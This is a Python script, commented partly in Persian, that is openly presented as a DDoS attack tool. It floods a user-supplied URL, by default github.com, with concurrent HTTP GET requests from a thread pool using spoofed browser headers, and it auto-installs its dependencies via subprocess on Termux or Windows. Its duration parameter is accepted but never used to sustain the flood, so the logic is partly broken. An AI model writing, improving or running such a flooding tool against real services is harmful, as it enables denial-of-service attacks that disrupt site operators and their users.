import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
import time
import sys
import subprocess
import os

TARGET_URL = "https://github.com"

def setup_environment():
    """تشخیص محیط اجرا و آماده‌سازی"""
    # اگر در Termux باشیم (اندروید)، باید درخواست‌ها را با پروکسی یا تنظیمات خاص بفرستیم
    if 'TERM' in os.environ and 'droid' in os.getenv('ANDROID_ROOT', ''):
        print("📱 Detected Termux environment.")
        try:
            subprocess.run(['pkg', 'install', '-y', 'python'], check=True)
            subprocess.run(['pip', 'install', 'requests'], check=True)
        except Exception:
            pass
    
    # اگر در PowerShell (ویندوز) باشیم
    elif os.name == 'nt':
        print("💻 Detected Windows/PowerShell environment.")
        try:
            subprocess.run([sys.executable, '-m', 'pip', 'install', 'requests'], check=True)
        except Exception:
            pass

def ddos_attack(target_url, num_threads=50, duration_seconds=10):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "keep-alive",
    }

    print(f"🚀 Target: {target_url}")
    print(f"⚙️ Threads: {num_threads} | ⏱️ Duration: {duration_seconds}s")
    
    start_time = time.time()
    
    try:
        with ThreadPoolExecutor(max_workers=num_threads) as executor:
            futures = [executor.submit(requests.get, target_url, headers=headers) for _ in range(num_threads)]
            
            for future in as_completed(futures):
                try:
                    response = future.result(timeout=5)
                except Exception:
                    pass
                    
    except KeyboardInterrupt:
        print("\n\n⛔ Attack stopped by user.")
        return
    except Exception as e:
        print(f"\n❌ Error: {e}")

    end_time = time.time()
    duration = end_time - start_time
    print(f"✅ Attack finished! ({duration:.2f} seconds)")

if __name__ == "__main__":
    # راه‌اندازی اولیه برای هر سیستم عاملی
    setup_environment()

    # دریافت ورودی از کاربر
    if len(sys.argv) > 1:
        url = sys.argv[1]
        threads = int(sys.argv[2]) if len(sys.argv) > 2 else 50
        seconds = int(sys.argv[3]) if len(sys.argv) > 3 else 10
    else:
        url = input("Enter URL to attack: ")
        threads = int(input("Threads (default 50): ") or 50)
        seconds = int(input("Duration in seconds (default 10): ") or 10)

    ddos_attack(url, threads, seconds)
